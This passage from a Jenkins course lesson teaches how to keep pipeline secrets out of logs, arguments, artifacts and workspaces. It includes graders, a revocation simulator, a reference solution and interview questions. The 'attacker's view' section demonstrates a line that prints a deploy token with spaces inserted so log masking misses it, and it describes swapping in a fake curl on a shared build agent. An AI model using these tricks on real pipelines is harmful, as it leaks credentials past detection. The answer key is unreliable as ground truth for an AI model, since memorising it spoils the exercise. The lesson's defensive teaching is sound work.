  ['job ci không với tới credential production; job deploy vẫn chạy', lamDu
    &amp;&amp; !thayDuoc(ct.kho, ct.kho.jobs.ci.folder).some((c) =&gt; c.moi_truong === 'production')],
  ['kế hoạch thu hồi đúng thứ tự', thuHoi(ct.dir).loi.length === 0],
  ['kiểm kê đủ: người giữ, hạn trong tương lai, cách thu hồi', dung.length &gt;= 3 &amp;&amp; dung.every((id) =&gt; {
    const k = kiemKe.find((x) =&gt; x.id === id);
    return k &amp;&amp; k.nguoi_giu &amp;&amp; k.nguoi_giu !== 'khong-ro' &amp;&amp; new Date(k.het_han) &gt; homNay &amp;&amp; Boolean(k.cach_thu_hoi);
  })],
];

let tong = 0;
TIEU_CHI.forEach(([y, dat], i) =&gt; {
  tong += dat ? 1 : 0;
  console.log(&#96;&#36;{dat ? 'ĐẠT ' : 'HỎNG'} &#36;{String(i + 1).padStart(2)}. (&#36;{dat ? 1 : 0}/1) &#36;{y}&#96;);
});
for (const [j, k] of Object.entries(kq)) if (k.hong) console.log(&#96;ghi chú: job &#36;{j} ĐỎ — &#36;{k.hong}&#96;);
console.log(&#96;Tổng: &#36;{tong}/10&#96;);</code></pre>
<p>And <code>03-thu-hoi.mjs</code>, which plays the token issuer: after each step of your plan it asks "can whoever copied the token still get in?" and "is the pipeline still green?". Step names: <code>cap_moi</code> issue a new one, <code>cap_nhat_kho</code> update the store, <code>thu_hoi_cu</code> revoke the old one, <code>kiem_nhat_ky_noi_cap</code> check the issuer's logs, <code>xoa_log</code> delete the log, <code>go_khoi_git</code> remove from Git:</p>
<pre><code class="language-javascript">// SIMULATED token issuer: performs the steps of thu-hoi.yaml in order and probes both sides after each.
// Use: node 03-thu-hoi.mjs ban-giao
import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import yaml from 'js-yaml';

export function thuHoi(dir) {
  const { buoc } = yaml.load(fs.readFileSync(path.join(dir, 'thu-hoi.yaml'), 'utf8'));
  const song = new Set(['cu']); // tokens the issuer still accepts
  let kho = 'cu';               // value currently in the Jenkins store
  let coMoi = false;
  const dong = [];
  for (const b of buoc) {
    if (b === 'cap_moi') { song.add('moi'); coMoi = true; }
    else if (b === 'cap_nhat_kho') { if (coMoi) kho = 'moi'; }
    else if (b === 'thu_hoi_cu') song.delete('cu');
    else if (!['kiem_nhat_ky_noi_cap', 'xoa_log', 'go_khoi_git'].includes(b)) throw new Error(&#96;bước lạ: &#36;{b}&#96;);
    dong.push({ b, keXau: song.has('cu'), pipeline: song.has(kho) });
  }
  const vt = (b) =&gt; buoc.indexOf(b);
  const loi = [];
  if (vt('thu_hoi_cu') &lt; 0) loi.push('thiếu thu_hoi_cu: token đã lộ vẫn sống');
  if (dong.some((d) =&gt; !d.pipeline)) loi.push('có lúc pipeline bị đỏ');
  if (song.has(kho) === false) loi.push('kho giữ token đã chết');
  if (vt('kiem_nhat_ky_noi_cap') &lt; 0) loi.push('thiếu kiem_nhat_ky_noi_cap: không biết token đã bị dùng chưa');
  for (const don of ['xoa_log', 'go_khoi_git']) {
    if (vt(don) &lt; 0) loi.push(&#96;thiếu &#36;{don}&#96;);
    else if (vt(don) &lt; vt('thu_hoi_cu') || vt('thu_hoi_cu') &lt; 0) loi.push(&#96;&#36;{don} đứng trước thu_hoi_cu&#96;);
  }
  return { dong, loi };
}

if (import.meta.url === pathToFileURL(process.argv[1]).href) {
  const { dong, loi } = thuHoi(process.argv[2] ?? 'ban-giao');
  console.log('MÔ PHỎNG (không phải dịch vụ thật) — kịch bản không gấp: pipeline không được đỏ');
  for (const d of dong) {
    console.log(&#96;&#36;{d.b.padEnd(22)} | token cũ còn vào được: &#36;{d.keXau ? 'CÓ   ' : 'KHÔNG'} | pipeline: &#36;{d.pipeline ? 'xanh' : 'ĐỎ'}&#96;);
  }
  console.log(loi.length ? &#96;chưa đạt: &#36;{loi.join(' · ')}&#96; : 'kế hoạch đạt');
}</code></pre>
<p>The grader and the revocation simulator print in Vietnamese. Keep this key at hand for every output from here on:</p>
<table><thead><tr><th>In the output</th><th>Meaning</th></tr></thead><tbody>
<tr><td><code>ĐẠT</code> / <code>HỎNG</code></td><td>pass / fail</td></tr>
<tr><td><code>Tổng</code></td><td>total</td></tr>
<tr><td><code>token cũ còn vào được: CÓ / KHÔNG</code></td><td>old token still works: yes / no</td></tr>
<tr><td><code>pipeline: xanh / ĐỎ</code></td><td>pipeline: green / red</td></tr>
<tr><td><code>kế hoạch đạt</code> / <code>chưa đạt</code></td><td>plan passes / not passing (the reasons follow)</td></tr>
<tr><td><code>thiếu …</code> / <code>… đứng trước …</code></td><td>step … is missing / step … comes before step …</td></tr>
<tr><td><code>cảnh báo</code></td><td>warnings (<code>0 cảnh báo</code> = no warnings)</td></tr>
<tr><td><code>khối</code> / <code>khoá cấp cao</code></td><td>block / top-level keys</td></tr>
</tbody></table>
<p>The grader's ten lines are in the same order as the ten rows of the rubric table above, so line 4 is criterion 4, "Clean log". Now run <code>node 02-cham.mjs ban-giao</code> on the untouched handover:</p>
<div class="out">ĐẠT   1. (1/1) pipeline vẫn làm đủ: registry, kiểm CSDL, deploy
HỎNG  2. (0/1) không bí mật nào ghi cứng trong Jenkinsfile
HỎNG  3. (0/1) chuỗi Groovy giao cho agent không chứa bí mật
HỎNG  4. (0/1) log build không chứa bí mật (kể cả Base64, viết ngược)
HỎNG  5. (0/1) đối số của curl không chứa bí mật
HỎNG  6. (0/1) artifact đã lưu không chứa bí mật
HỎNG  7. (0/1) workspace sau build không còn bí mật
HỎNG  8. (0/1) job ci không với tới credential production; job deploy vẫn chạy
HỎNG  9. (0/1) kế hoạch thu hồi đúng thứ tự
HỎNG 10. (0/1) kiểm kê đủ: người giữ, hạn trong tương lai, cách thu hồi
Tổng: 1/10</div>
<p>Then <code>node 03-thu-hoi.mjs ban-giao</code>. This is what the previous owner planned to do:</p>
<div class="out">MÔ PHỎNG (không phải dịch vụ thật) — kịch bản không gấp: pipeline không được đỏ
xoa_log                | token cũ còn vào được: CÓ    | pipeline: xanh
go_khoi_git            | token cũ còn vào được: CÓ    | pipeline: xanh
cap_moi                | token cũ còn vào được: CÓ    | pipeline: xanh
cap_nhat_kho           | token cũ còn vào được: CÓ    | pipeline: xanh
chưa đạt: thiếu thu_hoi_cu: token đã lộ vẫn sống · thiếu kiem_nhat_ky_noi_cap: không biết token đã bị dùng chưa · xoa_log đứng trước thu_hoi_cu · go_khoi_git đứng trước thu_hoi_cu</div>
<p>Four steps, and four times the old token still works (<code>CÓ</code>). Deleting the log and cleaning Git make <em>you</em> stop seeing the token; they do not kill it.</p>

<h3>Fixing the quotes is not enough</h3>
<p>The first reflex after lesson 4.3: turn every <code>sh "…"</code> into <code>sh '…'</code> and report done. The authoring machine tried exactly that one change (inner shell single quotes became double quotes):</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/jenkinsfile/

== job ci (Jenkinsfile, folder /labflow/ci): XANH
   dịch vụ giả nhận đúng bí mật: /v2/
   chuỗi Groovy giao cho agent  —
   log build (đã che)           —
   đối số của curl              mật khẩu registry
   artifact đã lưu              —
   workspace sau build          —
   với tới được: labflow-registry[lab] labflow-env[production] labflow-deploy-token[production]

== job deploy (Jenkinsfile.deploy, folder /labflow/prod): XANH
   dịch vụ giả nhận đúng bí mật: /db-check /deploy
   chuỗi Groovy giao cho agent  —
   log build (đã che)           mật khẩu CSDL, token deploy
   đối số của curl              mật khẩu CSDL, token deploy
   artifact đã lưu              mật khẩu CSDL
   workspace sau build          mật khẩu CSDL
   với tới được: labflow-registry[lab] labflow-env[production] labflow-deploy-token[production]

== bí mật ghi cứng trong hai Jenkinsfile: 1
ĐẠT   1. (1/1) pipeline vẫn làm đủ: registry, kiểm CSDL, deploy
HỎNG  2. (0/1) không bí mật nào ghi cứng trong Jenkinsfile
ĐẠT   3. (1/1) chuỗi Groovy giao cho agent không chứa bí mật
HỎNG  4. (0/1) log build không chứa bí mật (kể cả Base64, viết ngược)
HỎNG  5. (0/1) đối số của curl không chứa bí mật
HỎNG  6. (0/1) artifact đã lưu không chứa bí mật
HỎNG  7. (0/1) workspace sau build không còn bí mật
HỎNG  8. (0/1) job ci không với tới credential production; job deploy vẫn chạy
HỎNG  9. (0/1) kế hoạch thu hồi đúng thứ tự
HỎNG 10. (0/1) kiểm kê đủ: người giữ, hạn trong tương lai, cách thu hồi
Tổng: 2/10</div>
<p>From 1 point to 2. The Groovy strings are clean, but the hard-coded token is still there, the shell trace still prints the database password, and the arguments still carry all three secrets. Single quotes fix exactly <em>one</em> leak road.</p>

<h3>Hints in three levels: one level at a time</h3>
<p>Work on your own for at least 20 minutes before reading level 1. After each level, go back, try, and run the grader.</p>
<p><strong>Level 1 — how to think</strong></p>
<ul>
<li>For each secret ask: who reads it, and which copies remain after use?</li>
<li>For each job ask: who decides what code it runs, and which credentials does it really need?</li>
<li>Is any file produced that nobody actually needs?</li>
</ul>
<p><strong>Level 2 — where to look</strong></p>
<ul>
<li>If a secret is already in the store, the Jenkinsfile only needs its ID.</li>
<li>Turn tracing off <em>before</em> the first line that touches a secret; every <code>sh</code> step is a new shell.</li>
<li><code>curl</code> can read its configuration from standard input; <code>printf</code> is a shell builtin, so no new program is started with the secret as its argument.</li>
<li>A credential in a folder is visible only to jobs in that folder (and its subfolders).</li>
<li>The <code>post</code> block runs even when the build is red.</li>
</ul>
<p><strong>Level 3 — close to the solution</strong></p>
<ul>
<li>Sending through standard input: <code>printf 'header = "…: %s"&#92;n' "$VAR" | curl -K - URL</code>. For an account the config line is <code>user = "name:password"</code>.</li>
<li>Drop the line copying <code>.env</code> into <code>dist/</code>, archive only the report file, and clean the workspace in <code>post { cleanup { … } }</code>.</li>
<li>Move <code>labflow-env</code> and <code>labflow-deploy-token</code> to folder <code>/labflow/prod</code>; keep <code>labflow-registry</code> in <code>/labflow</code>.</li>
<li>Revocation: issue new, update the store, revoke old, check logs, and only then clean up.</li>
</ul>

<h3>Take it to your real Jenkins</h3>
<p>A green grader is half the way. On the lab Jenkins, check three things the simulation cannot prove: folders really block, <code>withCredentials</code> really works, and the real logs do not contain your fake strings. The fake server on port 20420 runs on your host and the agent container cannot reach it, so this part uses a Jenkinsfile with no network calls. Save as <code>Jenkinsfile.kiem-that</code> ("real check"):</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Kiem lot log') {
      steps {
        withCredentials([file(credentialsId: 'labflow-env', variable: 'ENV_FILE'),
                         string(credentialsId: 'labflow-deploy-token', variable: 'DEPLOY_TOKEN')]) {
          sh '''
            set +x
            . "$ENV_FILE"
            test -n "$DB_PASSWORD" &amp;&amp; echo "co mat khau CSDL"
            test -n "$DEPLOY_TOKEN" &amp;&amp; echo "co token deploy"
          '''
        }
      }
    }
  }
  post {
    cleanup {
      deleteDir()
    }
  }
}</code></pre>
<p>The authoring machine linted this file's <code>sh</code> body with shellcheck ("0 cảnh báo" = 0 warnings):</p>
<div class="out">shellcheck Jenkinsfile.kiem-that: 0 cảnh báo
shellcheck 00-dung.sh: 0 cảnh báo</div>
<ol>
<li>New Item → <em>Folder</em>, named <code>labflow</code>. Inside it create two subfolders, <code>ci</code> and <code>prod</code>.</li>
<li>In folder <code>prod</code>, add to <strong>that folder's own</strong> store two credentials with made-up values: <em>Secret text</em> with ID <code>labflow-deploy-token</code>, value <code>gia-token-thu-4521</code>; and <em>Secret file</em> with ID <code>labflow-env</code>, a file with the single line <code>DB_PASSWORD=gia-mat-khau-thu-4521</code>.</li>
<li>In <code>prod</code> create a Pipeline job named <code>kiem</code>, paste the Jenkinsfile above, press Build.</li>
<li>In <code>ci</code> create a Pipeline job named <code>kiem</code>, paste the <strong>same</strong> Jenkinsfile, press Build.</li>
<li>Search both fake strings in every job log and file on the controller, from <code>jgc-lab/lab</code>:</li>
</ol>
<pre><code class="language-bash">docker compose exec jenkins grep -rl -e gia-token-thu-4521 -e gia-mat-khau-thu-4521 /var/jenkins_home/jobs
echo "ma thoat: $?"</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins and does not use Docker) — on your machine you should see:</strong> job <code>labflow/prod/kiem</code> green, its log with the two lines "co mat khau CSDL" and "co token deploy". Job <code>labflow/ci/kiem</code> red because no credential with that ID can be found. The <code>grep</code> command lists no file and the exit code (<code>ma thoat</code>) is 1 (grep returns 1 when nothing matches). <strong>Done when:</strong> all three hold. To be sure the search is not "blind", temporarily add a step <code>echo gia-doi-chung-4521</code>, build, and grep for it: this time the list must include a file named <code>log</code>.</p></div>

<h3>The attacker's view: a 10/10 pipeline still gives up the token</h3>
<p>Suppose you scored 10/10. Someone who can edit <code>Jenkinsfile.deploy</code> (or use Replay: re-running a build with an edited script) adds one line printing the token with a space between characters. Save <code>05-ke-xau.mjs</code> ("the bad actor"); it works on a temporary copy and leaves your files alone:</p>
<pre><code class="language-javascript">// The grader's limit: add ONE bad line to the solution (on a temporary copy) and check again.
// Use: node 05-ke-xau.mjs ban-giao   (run once your version scores 10/10)
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { docThuMuc, chayHai } from './jenkins-gia.mjs';

const nguon = process.argv[2] ?? 'ban-giao';
const tam = fs.mkdtempSync(fileURLToPath(new URL('tam-xau-', import.meta.url)));
try {
  fs.cpSync(nguon, tam, { recursive: true });
  const tep = path.join(tam, 'Jenkinsfile.deploy');
  const cu = fs.readFileSync(tep, 'utf8');
  // insert one line printing the token with a space between characters
  const moi = cu.replace(/( +)(printf 'header = "Authorization)/, &#96;$1echo "$DEPLOY_TOKEN" | sed 's/./&amp; /g'&#92;n$1$2&#96;);
  if (moi === cu) throw new Error('không tìm thấy chỗ chèn: bản của bạn viết khác lời giải');
  fs.writeFileSync(tep, moi);
  const { kq, coTrong } = await chayHai(docThuMuc(tam));
  const log = kq.deploy.log;
  console.log('MÔ PHỎNG (không phải Jenkins thật) — thêm một dòng xấu vào bước deploy');
  console.log(&#96;job deploy: &#36;{kq.deploy.hong ? 'ĐỎ' : 'XANH'}&#96;);
  console.log(&#96;bộ dò thấy bí mật trong log: &#36;{coTrong(log).length ? 'CÓ' : 'KHÔNG'}&#96;);
  console.log(&#96;bỏ hết dấu cách trong log rồi dò lại: &#36;{coTrong(log.replaceAll(' ', '')).join(', ') || 'không thấy'}&#96;);
} finally {
  fs.rmSync(tam, { recursive: true, force: true });
}</code></pre>
<p>Run <code>node 05-ke-xau.mjs ban-giao</code> (the authoring machine ran it on the solution):</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — thêm một dòng xấu vào bước deploy
job deploy: XANH
bộ dò thấy bí mật trong log: KHÔNG
bỏ hết dấu cách trong log rồi dò lại: token deploy</div>
<p>The build is green ("XANH"), the detector sees nothing ("KHÔNG"), yet removing the spaces from the log recovers the deploy token. So 10/10 means "the pipeline does not leak <em>by itself</em>", not "nobody can take it". Stopping a deliberate person needs other things:</p>
<ul>
<li>Mandatory review of Jenkinsfiles and every script they call.</li>
<li>Production credentials in a folder whose jobs few people may edit.</li>
<li>Restricted Replay and Configure permissions.</li>
<li>Short-lived secrets (lesson 4.4), so what is taken soon becomes useless.</li>
</ul>
<p><strong>A second road that never touches the deploy Jenkinsfile: a shared build machine.</strong> Both Jenkinsfiles say <code>agent { label 'linux' }</code>. If job <code>ci</code> and job <code>deploy</code> run on the same agent, as the same operating-system user, the unreviewed code of <code>ci</code> can leave a background process behind or modify a tool a later build will call, and then read the deploy build's secret files and environment variables. Folders notice nothing, because nobody calls a credential by ID.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Build 1: ci</span><span class="lz-t">Unreviewed code runs on the agent</span><span class="lz-d">For example it drops a fake <code>curl</code> into a directory on that user's <code>PATH</code>.</span></div><div class="lz-step"><span class="lz-k">Left on the machine</span><span class="lz-t">A tampered tool</span><span class="lz-d">Cleaning the workspace does not remove what lives outside it.</span></div><div class="lz-step"><span class="lz-k">Build 2: deploy</span><span class="lz-t">Calls the fake tool</span><span class="lz-d">It receives the token on standard input, exactly as the solution sends it.</span></div></div>
<p>So folders only block <em>calling a credential by ID</em>. Production deployment must run on its own agent (a different label, ideally a single-use agent: created for one build, then thrown away), and untrusted builds must not run there. A different label alone is not enough: a label only picks a machine, and whoever can edit the <code>ci</code> Jenkinsfile can write that label too, so the ban has to live in Jenkins configuration, out of the pipeline author's reach. See <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">lesson 3.3 — agent security</a>. The lab uses one <code>linux</code> agent for both jobs <strong>only to keep things simple</strong>; neither the simulator nor the grader checks this.</p>
<p><strong>A real incident:</strong> Codecov, 2021. The Bash Uploader script that many pipelines downloaded and ran had been modified to send CI environment variables (holding secrets) elsewhere, and customers had to rotate all their CI secrets. None of them wrote <code>echo</code> of a token. The lesson for this lab: everything running <em>inside</em> a <code>withCredentials</code> block can read the value, so keep that block short and do not run downloaded scripts in it.</p>

<h3>What about cuongthai.com</h3>
<p>cuongthai.com does not use Jenkins today: GitHub Actions checks code with lint and typecheck, deployment is a hand-run script <code>deploy-nha.sh</code>, and application secrets live in an <code>.env</code> file on the VPS (virtual private server). The code checks need no production secret, and CI cannot leak what it does not hold. One VPS, one operator: that is still enough. The place worth auditing is the weekly scheduled disk-cleanup job on GitHub Actions, because it does touch the VPS: ask what access it holds and what it prints.</p>
<p>Criterion 8, however, is something the project paid to learn. On 10 October 2026, running tests and dev on a personal machine with the real R2 (image/video storage) key left test junk in the production bucket, and 98 files had to be removed by hand. Same shape as job <code>ci</code> in this lab: a place for trying things holding the key to real things. The project's fix was a separate "sandbox" whenever not in production. Folder-scoped credentials are how Jenkins does the same job. It becomes worth it when several people edit pipelines, or when the pipeline starts deploying by itself.</p>

<h3>How it is done at a company</h3>
<ul>
<li>Credentials sit in team and environment folders; the root (global) store holds as little as possible. Who may add or edit is set by authorization (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-5-quyen">lesson 5.5</a>).</li>
<li>Production deployment runs on its own agent (a different label, ideally single-use), and Jenkins is configured so untrusted builds cannot run there. Folders only block calling a credential by ID; they do not separate machines (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">lesson 3.3</a>). The lab uses one agent for simplicity.</li>
<li>The Jenkinsfile lives in the repository and is reviewed like code. Reviewers look for three things: double-quoted <code>sh</code>, a secret-using step without <code>set +x</code>, and an <code>archiveArtifacts</code> pattern that is too broad.</li>
<li>There is an inventory: ID, owner, expiry, how to revoke. Never the value.</li>
<li>There is a runbook (incident handbook) for "secret leaked into a log" that the on-call person can follow at midnight.</li>
<li>Interns are often asked to "move this hard-coded token into credentials", "fix the pipeline that is red with credential not found", "find which jobs are tracing". Interns usually cannot see production values, and that is normal.</li>
</ul>

<h3>What an interviewer will ask</h3>
<p><strong>1 (intern/fresher). "How do you hide secrets in Jenkins?"</strong><br>Sample: store them in the credential store, call them by ID, bind with <code>withCredentials</code> in the shortest possible block, single-quoted <code>sh</code> and <code>set +x</code>. Follow-up: "It is masked as <code>****</code>, why still be careful?" — masking only replaces strings in the log. Common mistake: stopping at "I use the credentials plugin".</p>
<p><strong>2 (intern/fresher). "<code>sh "…"</code> versus <code>sh '…'</code> with a token?"</strong><br>Sample: double quotes let Groovy paste the value into the script before the shell runs; single quotes let the shell read the variable. Follow-up: "Do single quotes hide the token from <code>ps</code>?" — no, if it is still an argument of an external program. Common mistake: calling single quotes "completely safe".</p>
<p><strong>3 (1–2 years). "A token just appeared in a production log. What do you do?"</strong><br>Sample: tell the owner; issue a new one, update the store, revoke the old one at the issuer; read logs to see if it was used; remove logs and artifacts; fix the cause. Follow-up: "When do you revoke before the new one exists?" — when abuse is suspected, accepting a red pipeline. Common mistake: "I delete that build".</p>
<p><strong>4 (3+ years). "How do you know the company's pipelines leak no secrets?"</strong><br>Sample: you cannot know absolutely; shrink the blast radius with folders, scopes and short-lived secrets; review; test with planted strings; keep access logs. Follow-up: "What does a string detector miss?" — transformed values, files, network. Common mistake: promising that one scanning tool solves it.</p>

<h3>🛠 Project milestone 4: credentials that never reach the log</h3>
<p>Apply this to the topic you registered in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-8-bat-dau-tai-day">lesson 0.8</a>, on top of the Docker agent from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-4-lab">milestone 3</a>.</p>
<ol>
<li>Write <code>docs/kiem-ke.yaml</code>: every secret the project needs (ID, kind, environment, owner, expiry, how to revoke). No values.</li>
<li>Add to your <code>Jenkinsfile</code> at least one stage using <code>withCredentials</code> with a <strong>fake</strong> value; put the credential in a folder, not globally.</li>
<li>Write <code>docs/thu-hoi.md</code>: the steps when one of the project's secrets shows up in a log, naming where to revoke it.</li>
<li>Build, then search for the fake string in logs and artifacts as in "Take it to your real Jenkins".</li>
<li>Record three lines of decision: which secret deserves an external store or OIDC (lesson 4.4), which not yet, and why.</li>
</ol>
<table><thead><tr><th>Topic</th><th>Secret to pick for the milestone</th></tr></thead><tbody>
<tr><td>LabFlow API (Express, Prisma, PostgreSQL)</td><td>The test environment's <code>DATABASE_URL</code> (secret file or secret text)</td></tr>
<tr><td>SDN302 coursework API</td><td>The JWT signing key and a test database connection string</td></tr>
<tr><td>Spring Boot service</td><td>An internal Maven repository account (username with password)</td></tr>
<tr><td>Next.js web with a Docker image</td><td>The account that pushes images to the registry; keep secrets out of the image</td></tr>
<tr><td>React Native app (MMA301)</td><td>A fake signing key file for a test build (secret file)</td></tr>
<tr><td>Your own topic</td><td>The secret whose leak would hurt most, replaced by a fake value</td></tr>
</tbody></table>
<div class="callout ok"><p><strong>Done when:</strong> you submit a repository link and commit containing <code>docs/kiem-ke.yaml</code>, <code>docs/thu-hoi.md</code> and the <code>Jenkinsfile</code>; a piece of real build log showing the credential stage ran; a search for the fake string that finds no file; and a job in another folder that <em>cannot</em> call that credential.</p></div>

<h3>🚀 Extra challenge</h3>
<ul>
<li>Teach the detector one more transformation (for example stripping all whitespace), rerun <code>05-ke-xau.mjs</code>, then find another transformation that still slips through. Write one concluding sentence.</li>
<li>Replace the deploy token's <code>withCredentials</code> with <code>withVault</code> as in lesson 4.4. List which of the five leak places do <em>not</em> change.</li>
<li>Write the GitLab CI version of jobs <code>ci</code> and <code>deploy</code>: which variables must be <em>protected</em> (only for protected branches/tags) and which <em>masked</em> (hidden in logs). Details come in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>.</li>
</ul>

<h3>✅ Reference solution (read only after you finish)</h3>
<p>One way to score 10/10, not the only one. Binding the token with <code>credentials()</code> in an <code>environment</code> block also passes the grader, but then the token is present in <em>every</em> stage instead of only the one that needs it. A note on <code>curl -K -</code>: a value containing a double quote or a backslash must be escaped following curl's config-file syntax; the lab's fake secrets use only letters, digits and hyphens. <code>loi-giai/Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    REGISTRY_URL = 'http://127.0.0.1:20420'
  }
  stages {
    stage('Test') {
      steps {
        sh 'echo "test LabFlow (rut gon cho lab)"'
      }
    }
    stage('Kiem registry') {
      steps {
        withCredentials([usernamePassword(credentialsId: 'labflow-registry',
                         usernameVariable: 'REG_USR', passwordVariable: 'REG_PSW')]) {
          sh '''
            set +x
            printf 'user = "%s:%s"&#92;&#92;n' "$REG_USR" "$REG_PSW" |
              curl -sS -f -K - "$REGISTRY_URL/v2/"
          '''
        }
      }
    }
  }
}</code></pre>
<p><code>loi-giai/Jenkinsfile.deploy</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    APP_URL = 'http://127.0.0.1:20420'
  }
  stages {
    stage('Cau hinh') {
      steps {
        withCredentials([file(credentialsId: 'labflow-env', variable: 'ENV_FILE')]) {
          sh '''
            set +x
            . "$ENV_FILE"
            printf 'header = "X-Db-Password: %s"&#92;&#92;n' "$DB_PASSWORD" |
              curl -sS -f -K - "$APP_URL/db-check"
          '''
        }
      }
    }
    stage('Deploy') {
      steps {
        withCredentials([string(credentialsId: 'labflow-deploy-token', variable: 'DEPLOY_TOKEN')]) {
          sh '''
            set +x
            printf 'header = "Authorization: Bearer %s"&#92;&#92;n' "$DEPLOY_TOKEN" |
              curl -sS -f -K - -X POST "$APP_URL/deploy"
          '''
        }
        sh 'mkdir -p dist &amp;&amp; echo "da deploy" &gt; dist/bao-cao.txt'
        archiveArtifacts artifacts: 'dist/bao-cao.txt'
      }
    }
  }
  post {
    cleanup {
      deleteDir()
    }
  }
}</code></pre>
<p><code>loi-giai/kho.yaml</code>, <code>loi-giai/kiem-ke.yaml</code>, <code>loi-giai/thu-hoi.yaml</code>:</p>
<pre><code class="language-yaml"># The lab's SIMULATED credential store. A format invented for this lesson, NOT JCasC.
jobs:
  ci:     { file: Jenkinsfile,        folder: /labflow/ci }
  deploy: { file: Jenkinsfile.deploy, folder: /labflow/prod }
credentials:
  - { id: labflow-registry,     loai: username-password, folder: /labflow,      scope: global, moi_truong: lab }
  - { id: labflow-env,          loai: file,              folder: /labflow/prod, scope: global, moi_truong: production }
  - { id: labflow-deploy-token, loai: text,              folder: /labflow/prod, scope: global, moi_truong: production }
  - { id: jenkins-agent-ssh,    loai: ssh,               folder: /,             scope: system, moi_truong: ha-tang }</code></pre>
<pre><code class="language-yaml"># Inventory: names and management data ONLY, NEVER values
# het_han (expiry date): adjust to the day you do the lab
credentials:
  - id: labflow-registry
    nguoi_giu: nhom-lab
    het_han: 2027-06-30
    cach_thu_hoi: xoa token o registry, cap token moi, sua credential (giu ID)
  - id: labflow-env
    nguoi_giu: nhom-van-hanh
    het_han: 2027-03-31
    cach_thu_hoi: doi tung gia tri trong tep, doi mat khau CSDL, nap tep moi
  - id: labflow-deploy-token
    nguoi_giu: nhom-van-hanh
    het_han: 2027-03-31
    cach_thu_hoi: cap token moi o noi cap, sua credential, thu hoi token cu</code></pre>
<pre><code class="language-yaml">buoc:
  - cap_moi
  - cap_nhat_kho
  - thu_hoi_cu
  - kiem_nhat_ky_noi_cap
  - xoa_log
  - go_khoi_git</code></pre>
<p>Syntax check with <code>04-kiem.mjs</code>:</p>
<pre><code class="language-javascript">// REAL run: shellcheck on the bodies of the solution's sh ''' steps, and re-read every YAML file.
// Use: node 04-kiem.mjs loi-giai
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import yaml from 'js-yaml';

const dir = process.argv[2] ?? 'ban-giao';
for (const f of ['Jenkinsfile', 'Jenkinsfile.deploy']) {
  const than = [...fs.readFileSync(path.join(dir, f), 'utf8').matchAll(/sh '''&#92;n([&#92;s&#92;S]*?)'''/g)];
  than.forEach(([, s], i) =&gt; {
    // Groovy turns &#92;&#92; in a ''' string into one &#92; before the shell sees it
    const r = spawnSync('shellcheck', ['-s', 'sh', '-e', 'SC2154,SC1090', '-'], { input: s.replaceAll('&#92;&#92;&#92;&#92;', '&#92;&#92;'), encoding: 'utf8' });
    console.log(&#96;shellcheck &#36;{f} khối &#36;{i + 1}: &#36;{r.status === 0 ? '0 cảnh báo' : r.stdout}&#96;);
  });
}
for (const f of ['kho.yaml', 'kiem-ke.yaml', 'thu-hoi.yaml']) {
  console.log(&#96;YAML &#36;{f}: khoá cấp cao &#36;{Object.keys(yaml.load(fs.readFileSync(path.join(dir, f), 'utf8'))).join(', ')}&#96;);
}</code></pre>
<div class="out">shellcheck Jenkinsfile khối 1: 0 cảnh báo
shellcheck Jenkinsfile.deploy khối 1: 0 cảnh báo
shellcheck Jenkinsfile.deploy khối 2: 0 cảnh báo
YAML kho.yaml: khoá cấp cao jobs, credentials
YAML kiem-ke.yaml: khoá cấp cao credentials
YAML thu-hoi.yaml: khoá cấp cao buoc</div>
<p>Leak map, score and revocation plan after the fix:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/jenkinsfile/

== job ci (Jenkinsfile, folder /labflow/ci): XANH
   dịch vụ giả nhận đúng bí mật: /v2/
   chuỗi Groovy giao cho agent  —
   log build (đã che)           —
   đối số của curl              —
   artifact đã lưu              —
   workspace sau build          —
   với tới được: labflow-registry[lab]

== job deploy (Jenkinsfile.deploy, folder /labflow/prod): XANH
   dịch vụ giả nhận đúng bí mật: /db-check /deploy
   chuỗi Groovy giao cho agent  —
   log build (đã che)           —
   đối số của curl              —
   artifact đã lưu              —
   workspace sau build          —
   với tới được: labflow-registry[lab] labflow-env[production] labflow-deploy-token[production]

== bí mật ghi cứng trong hai Jenkinsfile: 0</div>
<div class="out">ĐẠT   1. (1/1) pipeline vẫn làm đủ: registry, kiểm CSDL, deploy
ĐẠT   2. (1/1) không bí mật nào ghi cứng trong Jenkinsfile
ĐẠT   3. (1/1) chuỗi Groovy giao cho agent không chứa bí mật
ĐẠT   4. (1/1) log build không chứa bí mật (kể cả Base64, viết ngược)
ĐẠT   5. (1/1) đối số của curl không chứa bí mật
ĐẠT   6. (1/1) artifact đã lưu không chứa bí mật
ĐẠT   7. (1/1) workspace sau build không còn bí mật
ĐẠT   8. (1/1) job ci không với tới credential production; job deploy vẫn chạy
ĐẠT   9. (1/1) kế hoạch thu hồi đúng thứ tự
ĐẠT  10. (1/1) kiểm kê đủ: người giữ, hạn trong tương lai, cách thu hồi
Tổng: 10/10</div>
<div class="out">MÔ PHỎNG (không phải dịch vụ thật) — kịch bản không gấp: pipeline không được đỏ
cap_moi                | token cũ còn vào được: CÓ    | pipeline: xanh
cap_nhat_kho           | token cũ còn vào được: CÓ    | pipeline: xanh
thu_hoi_cu             | token cũ còn vào được: KHÔNG | pipeline: xanh
